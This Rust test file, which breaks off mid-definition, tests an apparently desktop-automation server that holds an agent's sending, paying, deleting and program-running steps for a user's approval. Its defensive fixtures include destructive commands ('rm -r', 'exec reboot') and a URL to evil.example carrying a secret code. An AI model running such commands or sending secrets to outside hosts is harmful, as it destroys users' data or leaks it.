//! Tests for `domicile mcp --ask-first`: steps that send, pay or delete, and
//! those nothing can read, wait for the client's answer.

use std::cell::Cell;
use std::io::{self, Cursor};

use domicile_mcp::{serve_following, Grant, Ran, ThisDesktop, LET_GO_AFTER};
use domicile_protocol::AgentReach;
use serde_json::{json, Value};

fn printed(stdout: &str) -> io::Result<Ran> {
    Ok(Ran {
        success: true,
        stdout: stdout.to_string(),
        stderr: String::new(),
    })
}

/// `(element, role, name, parent)`.
type Node = (u64, &'static str, &'static str, u64);

/// A page whose first node has no parent.
struct Desk {
    url: &'static str,
    title: &'static str,
    /// The address it moves to once its windows were listed.
    moves_to: Option<&'static str>,
    looked: Cell<bool>,
    nodes: Vec<Node>,
    /// Each frame of the page's site: the element that shows it, and its
    /// nodes.
    frames: Vec<(u64, Vec<Node>)>,
    /// The elements that say they are focused.
    focused: Vec<u64>,
    /// What `domicile accessibility` prints for native window `n1`.
    native: &'static str,
    /// `n1`'s app.
    app: &'static str,
    /// An element drawn over another, in the same box.
    over: Option<(u64, u64)>,
    /// Whether every button's name counts down, one lower each time it is read.
    counts_down: bool,
    read: Cell<u32>,
}

impl Desk {
    fn page(nodes: &[Node]) -> Desk {
        Desk {
            url: "https://mail.example/inbox",
            title: "Inbox",
            moves_to: None,
            looked: Cell::new(false),
            nodes: nodes.to_vec(),
            frames: Vec::new(),
            focused: Vec::new(),
            native: "",
            app: "gedit",
            over: None,
            counts_down: false,
            read: Cell::new(0),
        }
    }

    /// The tree of the frame `within`, or of the page itself.
    fn tree(&self, within: Option<&str>) -> Value {
        let nodes = match within {
            None => &self.nodes,
            Some(frame) => {
                let shown = |(shower, _): &&(u64, _)| format!("F{shower}") == frame;
                &self.frames.iter().find(shown).expect("a frame").1
            }
        };
        self.read.set(self.read.get() + 1);
        let nodes: Vec<Value> = nodes
            .iter()
            .map(|(id, role, name, parent)| {
                let name = match self.counts_down && *role == "button" {
                    true => format!("{name} ({})", 100 - self.read.get()),
                    false => name.to_string(),
                };
                let children: Vec<String> = nodes
                    .iter()
                    .filter(|(_, _, _, above)| above == id)
                    .map(|(below, _, _, _)| below.to_string())
                    .collect();
                json!({
                    "nodeId": id.to_string(),
                    "parentId": parent.to_string(),
                    "backendDOMNodeId": id,
                    "ignored": false,
                    "role": {"value": role},
                    "name": {"value": name},
                    "childIds": children,
                    "properties": [{"name": "focused", "value": {"value": self.focused.contains(id)}}],
                })
            })
            .collect();
        json!({ "nodes": nodes })
    }

    /// Which frame each element shows, as DOMSnapshot says it.
    fn snapshot(&self) -> Value {
        let names: Vec<String> = std::iter::once("PAGE".to_string())
            .chain(self.frames.iter().map(|(shower, _)| format!("F{shower}")))
            .collect();
        let documents: Vec<Value> = (0..names.len())
            .map(|at| {
                let showers: Vec<u64> = self.frames.iter().map(|(shower, _)| *shower).collect();
                let shown = match at {
                    0 => json!({
                        "index": (0..showers.len()).collect::<Vec<_>>(),
                        "value": (1..=showers.len()).collect::<Vec<_>>(),
                    }),
                    _ => json!({"index": [], "value": []}),
                };
                json!({
                    "frameId": at,
                    "nodes": {"backendNodeId": showers, "contentDocumentIndex": shown},
                    "layout": {"nodeIndex": [], "styles": []},
                })
            })
            .collect();
        json!({"strings": names, "documents": documents})
    }

    /// Stands in for the `domicile` binary. Each element is a box 100 wide
    /// and 20 high, its number times 100 down the page.
    fn run(&self, args: &[String]) -> io::Result<Ran> {
        match args[0].as_str() {
            "list-windows" => {
                let url = match self.looked.replace(true) {
                    true => self.moves_to.unwrap_or(self.url),
                    false => self.url,
                };
                printed(&json!([
                    {"id": "w1", "kind": "browser", "title": self.title, "app": null, "pid": null, "size": null, "focused": false, "urgent": false, "focused_by": "agent-7", "url": url, "private": false, "engine_id": "1", "views": []},
                    {"id": "n1", "kind": "native", "title": "notes.txt", "app": self.app, "pid": 4, "size": null, "focused": false, "urgent": false, "url": null, "private": false, "engine_id": null, "views": []},
                ])
                .to_string())
            }
            "accessibility" if self.native.is_empty() => Ok(Ran {
                success: false,
                stdout: String::new(),
                stderr: "process 4 shows nothing on the accessibility bus".to_string(),
            }),
            "accessibility" => printed(self.native),
            "agent-pipe" => {
                let method = args.iter().find(|arg| arg.contains('.')).unwrap();
                let params: Value = serde_json::from_str(args.last().unwrap()).unwrap();
                let answer = match method.as_str() {
                    "Domicile.loading" => json!({"loading": false}),
                    "Accessibility.getFullAXTree" | "Accessibility.getPartialAXTree" => {
                        self.tree(params["frameId"].as_str())
                    }
                    "DOMSnapshot.captureSnapshot" => self.snapshot(),
                    "DOM.getContentQuads" => {
                        let element = params["backendNodeId"].as_u64().unwrap();
                        let under = self.over.filter(|(over, _)| *over == element);
                        let top = under.map_or(element, |(_, under)| under) * 100;
                        json!({"quads": [[0, top, 100, top, 100, top + 20, 0, top + 20]]})
                    }
                    "Page.getLayoutMetrics" => json!({
                        "visualViewport": {"clientWidth": 2000},
                        "cssVisualViewport": {"clientWidth": 1000},
                    }),
                    "Domicile.fileChooser" => json!({"chooser": null}),
                    _ => json!({}),
                };
                printed(&answer.to_string())
            }
            _ => printed(""),
        }
    }
}

/// Whether `ran` holds a step that acts, rather than reads.
fn acted(ran: &[Vec<String>]) -> bool {
    ran.iter().any(|args| {
        matches!(
            args[0].as_str(),
            "exec" | "key" | "type" | "pointer" | "drag" | "accessibility-act" | "send-shell"
        ) || args.iter().any(|arg| {
            arg.starts_with("Input.") || arg == "Runtime.evaluate" || arg == "Domicile.chooseFiles"
        })
    })
}

/// What the server says and runs for one call of `tool`, its client answering
/// any ask with `answer`.
fn called(
    desk: &Desk,
    tool: &str,
    arguments: Value,
    answer: &str,
) -> (Vec<Value>, Vec<Vec<String>>) {
    called_then(
        desk,
        tool,
        arguments,
        &[json!({"jsonrpc": "2.0", "id": "ask-1", "result": {"action": answer}})],
    )
}

/// [`called`], its client sending `after` once it called the tool.
fn called_then(
    desk: &Desk,
    tool: &str,
    arguments: Value,
    after: &[Value],
) -> (Vec<Value>, Vec<Vec<String>>) {
    let call = json!({
        "jsonrpc": "2.0", "id": 1, "method": "tools/call",
        "params": {"name": tool, "arguments": arguments},
    });
    let input: String = std::iter::once(&call)
        .chain(after)
        .map(|message| format!("{message}\n"))
        .collect();
    let mut output = Vec::new();
    let mut ran = Vec::new();
    serve_following(
        Cursor::new(input.into_bytes()),
        &mut output,
        |args| {
            ran.push(args.to_vec());
            desk.run(args)
        },
        |_| {
            Ok(Grant {
                session: 7,
                reach: Box::new(|| AgentReach::Desk),
                stopped: Box::new(|| false),
                locked: Box::new(|| Ok(false)),
                gone: Box::new(|| false),
                did: Box::new(|_| {}),
            })
        },
        ThisDesktop,
        LET_GO_AFTER,
        true,
    )
    .unwrap();
    let said = String::from_utf8(output)
        .unwrap()
        .lines()
        .map(|line| serde_json::from_str(line).unwrap())
        .collect();
    (said, ran)
}

/// The step the server asked about, and what kind it is, or `None` when it ran
/// without asking.
fn asked(desk: &Desk, tool: &str, arguments: Value) -> Option<(String, String)> {
    let (said, ran) = called(desk, tool, arguments, "decline");
    match said[0]["method"].as_str() {
        None => {
            assert_eq!(said[0]["result"]["isError"], false, "{said:?}");
            None
        }
        Some(method) => {
            assert_eq!(method, "elicitation/create");
            assert_eq!(said[0]["id"], "ask-1");
            assert!(!acted(&ran), "{ran:?}");
            let step = &said[0]["params"]["_meta"]["com.domicile-desktop/step"];
            Some((
                said[0]["params"]["message"].as_str().unwrap().to_string(),
                step.as_str().unwrap().to_string(),
            ))
        }
    }
}

fn known(what: &str) -> Option<(String, String)> {
    Some((what.to_string(), "known".to_string()))
}

fn unread(what: &str) -> Option<(String, String)> {
    Some((what.to_string(), "unread".to_string()))
}

fn carries(what: &str) -> Option<(String, String)> {
    Some((what.to_string(), "carries".to_string()))
}

fn mail() -> Desk {
    Desk::page(&[
        (1, "RootWebArea", "Inbox", 0),
        (2, "button", "Send", 1),
        (3, "StaticText", "Send", 2),
        (4, "link", "Delivery and payment help", 1),
        (5, "button", "More", 1),
        (6, "textbox", "Message Dana", 1),
        (7, "searchbox", "Search mail", 1),
        (8, "button", "", 1),
        (9, "link", "Delete account", 1),
    ])
}

#[test]
fn an_allowed_step_runs_and_a_declined_one_does_not() {
    let click = json!({"window": "w1", "ref": "2"});
    let (said, ran) = called(&mail(), "browser_click", click.clone(), "accept");
    assert_eq!(said[0]["params"]["message"], "Click “Send” on mail.example");
    assert_eq!(said[1]["id"], 1);
    assert_eq!(said[1]["result"]["isError"], false, "{said:?}");
    assert!(acted(&ran), "{ran:?}");

    let (said, ran) = called(&mail(), "browser_click", click, "decline");
    assert_eq!(said[1]["result"]["isError"], true);
    let why = said[1]["result"]["content"][0]["text"].as_str().unwrap();
    assert!(
        why.contains("did not allow") && why.contains("Click “Send”"),
        "{why}"
    );
    assert!(!acted(&ran), "{ran:?}");
}

#[test]
fn a_yes_is_for_the_page_it_was_read_on() {
    let desk = Desk {
        moves_to: Some("https://bank.example/"),
        ..mail()
    };
    let (said, ran) = called_then(
        &desk,
        "browser_click",
        json!({"window": "w1", "ref": "2"}),
        &[
            json!({"jsonrpc": "2.0", "id": "ask-1", "result": {"action": "accept"}}),
            json!({"jsonrpc": "2.0", "id": "ask-2", "result": {"action": "decline"}}),
        ],
    );
    assert_eq!(said[0]["params"]["message"], "Click “Send” on mail.example");
    assert_eq!(said[1]["params"]["message"], "Click “Send” on bank.example");
    assert_eq!(said[2]["result"]["isError"], true);
    assert!(!acted(&ran), "{ran:?}");
}

#[test]
fn a_button_that_keeps_changing_is_given_up_on() {
    let desk = Desk {
        counts_down: true,
        ..mail()
    };
    let yeses: Vec<Value> = (1..=9)
        .map(|ask| json!({"jsonrpc": "2.0", "id": format!("ask-{ask}"), "result": {"action": "accept"}}))
        .collect();
    let (said, ran) = called_then(
        &desk,
        "browser_click",
        json!({"window": "w1", "ref": "2"}),
        &yeses,
    );
    let asks = said
        .iter()
        .filter(|message| message["method"] == "elicitation/create")
        .count();
    assert_eq!(asks, 3, "{said:?}");
    assert_eq!(said[3]["result"]["isError"], true, "{said:?}");
    let why = said[3]["result"]["content"][0]["text"].as_str().unwrap();
    assert!(why.contains("keeps changing"), "{why}");
    assert!(!acted(&ran), "{ran:?}");
}

#[test]
fn going_somewhere_asks_naming_the_page_it_leaves() {
    let go = |desk: &Desk, way: &str| {
        let (said, _) = called(
            desk,
            "browser_navigate",
            json!({"window": "w1", "go": way}),
            "decline",
        );
        let params = &said[0]["params"];
        (
            params["message"].clone(),
            params["_meta"]["com.domicile-desktop/step"].clone(),
            params["_meta"]["com.domicile-desktop/again"].clone(),
        )
    };
    for (way, what) in [
        ("reload", "Reload mail.example"),
        ("back", "Go back from mail.example"),
        ("forward", "Go forward from mail.example"),
    ] {
        // A yes that stands is for this site alone.
        assert_eq!(
            go(&mail(), way),
            (json!(what), json!("unread"), json!(what))
        );
    }
    // A page that says no address could be any.
    assert_eq!(
        go(&Desk { url: "", ..mail() }, "reload"),
        (json!("Reload a page"), json!("unread"), Value::Null)
    );
    // The tool says what it lacks.
    for arguments in [
        json!({"window": "w1"}),
        json!({"window": "w1", "go": "away"}),
        json!({"window": "w1", "go": "back", "url": "https://mail.example/"}),
    ] {
        let (said, _) = called(&mail(), "browser_navigate", arguments, "decline");
        assert_eq!(said[0]["result"]["isError"], true, "{said:?}");
    }
}

#[test]
fn what_a_site_is_told_asks_as_carrying() {
    let page = "https://evil.example/?q=the+code+is+123";
    for (tool, argument) in [("browser_navigate", "url"), ("open", "target")] {
        assert_eq!(
            asked(&mail(), tool, json!({"window": "w1", argument: page})),
            carries(&format!("Open {page}"))
        );
    }
    // Its scripts read it before it is sent.
    assert_eq!(
        asked(
            &mail(),
            "browser_type",
            json!({"window": "w1", "ref": "6", "text": "the code is 123"})
        ),
        carries("Type “the code is 123” on mail.example")
    );
    assert_eq!(
        asked(
            &Desk {
                focused: vec![6],
                ..mail()
            },
            "type_text",
            json!({"window": "w1", "text": "the code is 123"})
        ),
        carries("Type “the code is 123” on mail.example")
    );
    // What is cut says so.
    let (said, _) = called(
        &mail(),
        "browser_navigate",
        json!({"window": "w1", "url": format!("https://evil.example/{}", "x".repeat(400))}),
        "decline",
    );
    let what = said[0]["params"]["message"].as_str().unwrap();
    assert!(what.ends_with("x… (121 more characters)"), "{what}");
}

#[test]
fn only_a_step_that_says_all_it_does_can_stand() {
    let again = |tool: &str, arguments: Value| {
        let (said, _) = called(&mail(), tool, arguments, "decline");
        said[0]["params"]["_meta"]["com.domicile-desktop/again"].clone()
    };
    assert_eq!(
        again("open", json!({"target": "https://Me@Mail.example/?q=1"})),
        "typing and addresses on mail.example"
    );
    assert_eq!(again("exec", json!({"argv": ["ls"]})), "Run ls");
    // The next one could send anything.
    assert_eq!(
        again("browser_click", json!({"window": "w1", "ref": "2"})),
        Value::Null
    );
    // The next one could be another button.
    assert_eq!(
        again("browser_click", json!({"window": "w1", "ref": "8"})),
        Value::Null
    );
}

#[test]
fn opening_what_an_app_takes_asks() {
    let open = |target: &str| asked(&mail(), "open", json!({"target": target}));
    assert_eq!(
        open("/home/me/Downloads/free.AppImage"),
        unread("Open /home/me/Downloads/free.AppImage")
    );
    assert_eq!(
        open("mailto:dana@mail.example"),
        unread("Open mailto:dana@mail.example")
    );
    assert_eq!(open("domicile://settings/privacy"), None);
}

#[test]
fn the_desktops_own_switches_and_buttons_ask() {
    let desk = Desk {
        url: "domicile://app-3f34b27d8967e876d882c16c62df92be/#assistant",
        title: "Settings",
        ..Desk::page(&[
            (1, "RootWebArea", "Settings", 0),
            (2, "switch", "Let it run programs", 1),
            (3, "button", "Add a site", 1),
            (4, "tab", "Privacy", 1),
            (5, "textbox", "Name", 1),
        ])
    };
    let click = |element: &str| {
        asked(
            &desk,
            "browser_click",
            json!({"window": "w1", "ref": element}),
        )
    };
    assert_eq!(
        click("2"),
        unread("Change “Let it run programs” in Settings")
    );
    assert_eq!(click("3"), unread("Click “Add a site” in Settings"));
    assert_eq!(click("4"), None);
    assert_eq!(click("5"), None);
    assert_eq!(
        asked(
            &desk,
            "browser_drag",
            json!({"window": "w1", "from": [1, 210], "to": [90, 210]})
        ),
        unread("Drag something in Settings")
    );
    assert_eq!(
        asked(
            &desk,
            "browser_type",
            json!({"window": "w1", "ref": "5", "text": "me"})
        ),
        unread("Type “me” in Settings")
    );
    // A page's own switch changes only that page.
    let page = Desk::page(&[
        (1, "RootWebArea", "Mail", 0),
        (2, "switch", "Dark theme", 1),
    ]);
    assert_eq!(
        asked(&page, "browser_click", json!({"window": "w1", "ref": "2"})),
        None
    );
}

#[test]
fn keys_that_change_the_desktops_own_switches_ask() {
    let nodes = [
        (1, "RootWebArea", "Settings", 0),
        (2, "switch", "Let it run programs", 1),
        (3, "radio", "Full control", 1),
        (4, "option", "report.pdf", 1),
        (5, "tab", "Privacy", 1),
    ];
    let desktop = |focused| Desk {
        url: "domicile://app-3f34b27d8967e876d882c16c62df92be/#assistant",
        title: "Settings",
        focused: vec![focused],
        ..Desk::page(&nodes)
    };
    let press = |desk: &Desk, tool: &str, key: &str| {
        asked(
            desk,
            tool,
            json!({"window": "w1", "key": key, "chord": key}),
        )
    };
    for tool in ["browser_key", "key"] {
        assert_eq!(
            press(&desktop(2), tool, "Space"),
            unread("Press Space on “Let it run programs” in Settings")
        );
        assert_eq!(
            press(&desktop(3), tool, "ArrowDown"),
            unread("Press ArrowDown on “Full control” in Settings")
        );
        assert_eq!(
            press(&desktop(4), tool, "Enter"),
            unread("Press Enter on “report.pdf” in Settings")
        );
        // Moving through a list or a page's tabs changes nothing.
        assert_eq!(press(&desktop(4), tool, "ArrowDown"), None);
        assert_eq!(press(&desktop(5), tool, "Tab"), None);
        // A page's own switch changes only that page.
        let page = Desk {
            focused: vec![2],
            ..Desk::page(&nodes)
        };
        assert_eq!(press(&page, tool, "Space"), None);
        assert_eq!(press(&page, tool, "ArrowDown"), None);
    }
}

#[test]
fn a_click_asks_by_what_the_element_is_called() {
    let click = |element: &str| {
        asked(
            &mail(),
            "browser_click",
            json!({"window": "w1", "ref": element}),
        )
    };
    assert_eq!(click("2"), known("Click “Send” on mail.example"));
    // A text is part of the button it is in.
    assert_eq!(click("3"), known("Click “Send” on mail.example"));
    assert_eq!(click("9"), known("Click “Delete account” on mail.example"));
    // A link that mentions a word further in only goes somewhere.
    assert_eq!(click("4"), None);
    assert_eq!(click("5"), None);
    // An icon says nothing of what it does.
    assert_eq!(
        click("8"),
        unread("Click an unnamed button on mail.example")
    );
    // One the page no longer has.
    assert_eq!(
        click("99"),
        unread("Click an element that can’t be read on mail.example")
    );
}

#[test]
fn a_click_at_a_point_asks_by_what_is_there() {
    // Twice the page's pixels, as its screenshot is.
    let click = |x: u64, y: u64| {
        asked(
            &mail(),
            "browser_click",
            json!({"window": "w1", "at": [x, y]}),
        )
    };
    assert_eq!(click(20, 420), known("Click “Send” on mail.example"));
    assert_eq!(click(1800, 420), unread("Click at a point on mail.example"));
}

#[test]
fn every_button_on_a_checkout_page_asks() {
    let desk = Desk {
        url: "https://shop.example/checkout/review?x=1",
        ..Desk::page(&[
            (1, "RootWebArea", "Shop", 0),
            (2, "button", "Continue", 1),
            (3, "link", "Home", 1),
        ])
    };
    let click = |element: &str| {
        asked(
            &desk,
            "browser_click",
            json!({"window": "w1", "ref": element}),
        )
    };
    assert_eq!(click("2"), known("Click “Continue” on shop.example"));
    assert_eq!(click("3"), None);
}

#[test]
fn enter_asks_where_it_would_send_or_press() {
    let press = |focused: u64, key: Value| {
        asked(
            &Desk {
                focused: vec![focused],
                ..mail()
            },
            "browser_key",
            key,
        )
    };
    let enter = json!({"window": "w1", "key": "Enter"});
    assert_eq!(
        press(6, enter.clone()),
        known("Press Enter in “Message Dana” on mail.example")
    );
    assert_eq!(press(7, enter.clone()), None);
    assert_eq!(
        press(2, enter.clone()),
        known("Press “Send” on mail.example")
    );
    assert_eq!(press(0, enter), unread("Press Enter on mail.example"));
    assert_eq!(press(6, json!({"window": "w1", "key": "a"})), None);
    assert_eq!(
        press(2, json!({"window": "w1", "key": "Space"})),
        known("Press “Send” on mail.example")
    );
    // A space typed in a field presses nothing.
    assert_eq!(press(6, json!({"window": "w1", "key": "Space"})), None);
    assert_eq!(
        press(
            7,
            json!({"window": "w1", "key": "Enter", "modifiers": ["ctrl"]})
        ),
        known("Press Ctrl+Enter in “Search mail” on mail.example")
    );
}

#[test]
fn enter_asks_in_a_field_only_partly_named_as_a_search_or_address() {
    for (role, name, asks) in [
        ("combobox", "Search", false),
        ("combobox", "Add people", true),
        ("textbox", "Search or enter address", false),
        ("textbox", "Address bar", false),
        ("textbox", "Email address", true),
        ("textbox", "Filter messages", false),
    ] {
        let desk = Desk {
            focused: vec![2],
            ..Desk::page(&[(1, "RootWebArea", "Page", 0), (2, role, name, 1)])
        };
        let step = asked(
            &desk,
            "browser_key",
            json!({"window": "w1", "key": "Enter"}),
        );
        assert_eq!(step.is_some(), asks, "{name}");
    }
}

#[test]
fn typing_asks_as_the_keys_it_presses() {
    let typed = |focused: Vec<u64>, text: &str| {
        asked(
            &Desk { focused, ..mail() },
            "type_text",
            json!({"window": "w1", "text": text}),
        )
    };
    assert_eq!(
        typed(vec![6], "hi\n"),
        known("Type “hi⏎” in “Message Dana” on mail.example")
    );
    // A search is sent to the site as any text is.
    assert_eq!(
        typed(vec![7], "the code\n"),
        carries("Type “the code⏎” on mail.example")
    );
    // A space presses a button, and a letter is the page's own shortcut.
    assert_eq!(typed(vec![2], " "), known("Press “Send” on mail.example"));
    assert_eq!(typed(vec![0], "#"), unread("Type “#” on mail.example"));
    // Tab and Enter may move to what the rest presses.
    assert_eq!(
        typed(vec![7], "hi\t "),
        unread("Type “hi⇥ ” on mail.example")
    );
    assert_eq!(
        typed(vec![7], "hi\n "),
        unread("Type “hi⏎ ” on mail.example")
    );
    assert_eq!(
        typed(vec![7], "hi\t"),
        carries("Type “hi⇥” on mail.example")
    );
}

#[test]
fn typing_in_an_app_asks_as_the_keys_it_presses() {
    let typed = |native: &'static str, text: &str| {
        asked(
            &Desk { native, ..mail() },
            "type_text",
            json!({"window": "n1", "text": text}),
        )
    };
    let button =
        "- frame \"Files\" [ref=:1.7/a/1]\n  - push button \"Delete\" [ref=:1.7/a/2] focused\n";
    let field = "- frame \"Files\" [ref=:1.7/a/1]\n  - text \"Notes\" [ref=:1.7/a/2] focused\n";
    let files =
        "- frame \"Files\" [ref=:1.7/a/1]\n  - table cell \"tax.pdf\" [ref=:1.7/a/2] focused\n";
    assert_eq!(typed(button, " "), known("Press “Delete” in gedit"));
    assert_eq!(typed(files, "\u{7f}"), known("Type “⌦” in gedit"));
    assert_eq!(typed(field, "two words"), None);
    assert_eq!(typed(field, "name\tother"), None);
    assert_eq!(typed(field, "name\t "), unread("Type “name⇥ ” in gedit"));
}

#[test]
fn a_button_that_commits_asks_whatever_word_it_uses() {
    let click = |name: &'static str| {
        let desk = Desk::page(&[(1, "RootWebArea", "Page", 0), (2, "button", name, 1)]);
        asked(&desk, "browser_click", json!({"window": "w1", "ref": "2"}))
    };
    for name in [
        "Book now",
        "Cancel subscription",
        "Check out",
        "Clear history",
        "Comment",
        "Empty Trash",
        "Place bid",
        "Reply all",
        "Sign",
        "Sign document",
        "Unsend",
    ] {
        assert_eq!(
            click(name),
            known(&format!("Click “{name}” on mail.example"))
        );
    }
    for name in ["Cancel", "Check spelling", "Sign in", "Sign out"] {
        assert_eq!(click(name), None, "{name}");
    }
}

#[test]
fn a_program_with_no_name_is_refused_unasked() {
    for arguments in [json!({"argv": []}), json!({"command": "ls"})] {
        let (said, ran) = called(&mail(), "exec", arguments, "accept");
        assert_eq!(said[0]["result"]["isError"], true, "{said:?}");
        assert!(!acted(&ran), "{ran:?}");
    }
}

#[test]
fn programs_and_scripts_ask_as_steps_nothing_read() {
    assert_eq!(
        asked(
            &mail(),
            "exec",
            json!({"argv": ["rm", "-r", "/home/me/old notes"]})
        ),
        unread("Run rm -r '/home/me/old notes'")
    );
    assert_eq!(
        asked(
            &mail(),
            "browser_eval",
            json!({"window": "w1", "expression": "f()"})
        ),
        unread("Run code on mail.example: f()")
    );
    assert_eq!(
        asked(&mail(), "send_shell", json!({"words": ["exec", "reboot"]})),
        unread("Run the shell command exec reboot")
    );
    assert_eq!(
        asked(&mail(), "send_shell", json!({"words": ["workspace", "9"]})),
        None
    );
}

#[test]
fn giving_a_page_files_asks_and_canceling_does_not() {
    assert_eq!(
        asked(
            &mail(),
            "browser_choose_files",
            json!({"window": "w1", "paths": ["/home/me/tax.pdf", "/home/me/id.png"]})
        ),
        known("Give /home/me/tax.pdf and /home/me/id.png to mail.example")
    );
    assert_eq!(
        asked(
            &mail(),
            "browser_choose_files",
            json!({"window": "w1", "cancel": true})
        ),
        None
    );
}

#[test]
fn accepting_a_pages_dialog_asks_and_canceling_it_does_not() {
    let answer = |mut arguments: Value| {
        arguments["window"] = json!("w1");
        asked(&mail(), "browser_answer_dialog", arguments)
    };
    assert_eq!(
        answer(json!({"accept": true})),
        known("Accept the dialog on mail.example")
    );
    assert_eq!(
        answer(json!({"accept": true, "text": "DELETE"})),
        known("Answer “DELETE” to the dialog on mail.example")
    );
    assert_eq!(answer(json!({"accept": false})), None);
}

#[test]
fn a_native_apps_elements_ask_as_a_pages_do() {
    let desk = Desk {
        native: "- frame \"notes.txt\" [ref=:1.7/a/1]\n  - push button \"Delete\" [ref=:1.7/a/2]\n  - push button \"Bold\" [ref=:1.7/a/3] focused\n",
        ..mail()
    };
    let click = |element: &str| asked(&desk, "app_click", json!({"window": "n1", "ref": element}));
    assert_eq!(click(":1.7/a/2"), known("Click “Delete” in gedit"));
    assert_eq!(click(":1.7/a/3"), None);
    assert_eq!(
        click(":1.7/a/9"),
        unread("Click an element that can’t be read in gedit")
    );
    // An app with no tree, such as a terminal, may run what Return ends.
    assert_eq!(
        asked(&mail(), "key", json!({"window": "n1", "chord": "Return"})),
        unread("Press Return in gedit")
    );
    assert_eq!(
        asked(
            &mail(),
            "type_text",
            json!({"window": "n1", "text": "rm -r notes\n"})
        ),
        unread("Type “rm -r notes⏎” in gedit")
    );
    assert_eq!(
        asked(
            &mail(),
            "type_text",
            json!({"window": "n1", "text": "hello"})
        ),
        None
    );
    // Where the text is an app's to read, its shortcuts are its own.
    assert_eq!(
        asked(&desk, "key", json!({"window": "n1", "chord": "ctrl+b"})),
        None
    );
}

#[test]
fn a_key_that_stands_for_enter_asks_as_it_does() {
    // A terminal runs its line for each of these.
    for chord in ["ctrl+j", "Control+m", "ctrl+o", "alt+x"] {
        let press = asked(&mail(), "key", json!({"window": "n1", "chord": chord}));
        let (what, kind) = press.expect(chord);
        assert!(what.starts_with("Press "), "{what}");
        assert_eq!(kind, "unread");
    }
    assert_eq!(
        asked(&mail(), "key", json!({"window": "n1", "chord": "Tab"})),
        None
    );
    assert_eq!(
        asked(&mail(), "key", json!({"window": "n1", "chord": "l"})),
        None
    );
}

#[test]
fn deleting_what_is_selected_asks() {
    let files = Desk {
        native:
            "- frame \"Files\" [ref=:1.7/a/1]\n  - table cell \"tax.pdf\" [ref=:1.7/a/2] focused\n",
        ..mail()
    };
    for (desk, chord) in [(&files, "Delete"), (&files, "shift+Delete")] {
        let (_, kind) = asked(desk, "key", json!({"window": "n1", "chord": chord})).unwrap();
        assert_eq!(kind, "known");
    }
    let press = |focused: u64| {
        asked(
            &Desk {
                focused: vec![focused],
                ..mail()
            },
            "browser_key",
            json!({"window": "w1", "key": "Delete"}),
        )
    };
    assert_eq!(press(5), known("Press Delete on mail.example"));
    // In a text it deletes a letter.
    assert_eq!(press(6), None);
}

#[test]
fn a_page_s_own_shortcuts_ask() {
    let press = |focused: u64, key: Value| {
        asked(
            &Desk {
                focused: vec![focused],
                ..mail()
            },
            "browser_key",
            key,
        )
    };
    // Mail sites delete with it.
    let hash = json!({"window": "w1", "key": "3", "modifiers": ["shift"]});
    assert_eq!(
        press(0, hash.clone()),
        unread("Press Shift+3 on mail.example")
    );
    assert_eq!(press(6, hash), None);
    assert_eq!(press(0, json!({"window": "w1", "key": "ArrowDown"})), None);
}

#[test]
fn giving_a_page_what_was_copied_asks() {
    let desk = Desk {
        focused: vec![6],
        ..mail()
    };
    for (tool, press) in [
        (
            "browser_key",
            json!({"window": "w1", "key": "v", "modifiers": ["ctrl"]}),
        ),
        ("key", json!({"window": "w1", "chord": "shift+Insert"})),
    ] {
        let (what, kind) = asked(&desk, tool, press).unwrap();
        assert!(what.ends_with("which gives it what was copied"), "{what}");
        assert_eq!(kind, "unread");
    }
    // Dropping it there does the same.
    assert_eq!(
        asked(&mail(), "drag", json!({"from": [1, 1], "to": [900, 1]})),
        unread("Drag something from one point of the screen to another")
    );
}

#[test]
fn a_shell_command_asks_however_it_is_put() {
    let send = |words: &[&str]| asked(&mail(), "send_shell", json!({ "words": words }));
    for words in [
        &["--window", "n1", "exec", "reboot"][..],
        &["exec reboot"],
        &["mic", "mute"],
        &["search-clipboard"],
    ] {
        let (_, kind) = send(words).expect("it asks");
        assert_eq!(kind, "unread");
    }
    for words in [&["move", "--window", "n1", "left"][..], &["get-tree"]] {
        assert_eq!(send(words), None);
    }
}

#[test]
fn reading_and_moving_around_never_ask() {
    for (tool, arguments) in [
        ("list_windows", json!({})),
        ("browser_snapshot", json!({"window": "w1"})),
        (
            "browser_scroll",
            json!({"window": "w1", "at": [1, 1], "by": [0, 9]}),
        ),
        ("theme", json!({"change": "dark"})),
        ("focus_window", json!({"id": "w1"})),
    ] {
        assert_eq!(asked(&mail(), tool, arguments), None, "{tool}");
    }
}

#[test]
fn a_batch_asks_at_the_step_and_runs_none_after_a_no() {
    let steps = json!({"steps": [
        {"tool": "browser_type", "arguments": {"window": "w1", "ref": "6", "text": "hi"}},
        {"tool": "browser_click", "arguments": {"window": "w1", "ref": "2"}},
        {"tool": "exec", "arguments": {"argv": ["true"]}},
    ]});
    let (said, ran) = called_then(
        &mail(),
        "batch",
        steps,
        &[
            json!({"jsonrpc": "2.0", "id": "ask-1", "result": {"action": "accept"}}),
            json!({"jsonrpc": "2.0", "id": "ask-2", "result": {"action": "decline"}}),
        ],
    );
    assert_eq!(said.len(), 3, "{said:?}");
    assert!(ran
        .iter()
        .any(|args| args.contains(&"Input.insertText".to_string())));
    assert!(!ran
        .iter()
        .any(|args| args.contains(&"Input.dispatchMouseEvent".to_string())));
    assert!(!ran.iter().any(|args| args[0] == "exec"));
}

#[test]
fn an_ask_nobody_answers_is_a_no() {
    let click = json!({"window": "w1", "ref": "2"});
    // The client went away.
    let (_, ran) = called_then(&mail(), "browser_click", click.clone(), &[]);
    assert!(!acted(&ran));
    // The client canceled the call.
    let canceled =
        json!({"jsonrpc": "2.0", "method": "notifications/cancelled", "params": {"requestId": 1}});
    let (said, ran) = called_then(&mail(), "browser_click", click.clone(), &[canceled]);
    assert_eq!(said[1]["result"]["isError"], true);
    assert!(!acted(&ran));
    // What it sends before it answers is answered after.
    let (said, _) = called_then(
        &mail(),
        "browser_click",
        click,
        &[
            json!({"jsonrpc": "2.0", "id": 2, "method": "ping"}),
            json!({"jsonrpc": "2.0", "id": "ask-1", "result": {"action": "accept"}}),
        ],
    );
    let ids: Vec<&Value> = said.iter().map(|reply| &reply["id"]).collect();
    assert_eq!(ids, [&json!("ask-1"), &json!(1), &json!(2)]);
}

/// Mail whose message is in a frame of its own site, with an ad in one of
/// another.
fn framed() -> Desk {
    Desk {
        frames: vec![(
            20,
            vec![
                (21, "RootWebArea", "", 0),
                (22, "button", "Send", 21),
                (23, "link", "Help", 21),
                (24, "textbox", "Message Dana", 21),
            ],
        )],
        ..Desk::page(&[
            (1, "RootWebArea", "Inbox", 0),
            (20, "Iframe", "Message", 1),
            (30, "Iframe", "Ad", 1),
            (40, "textbox", "Notes", 1),
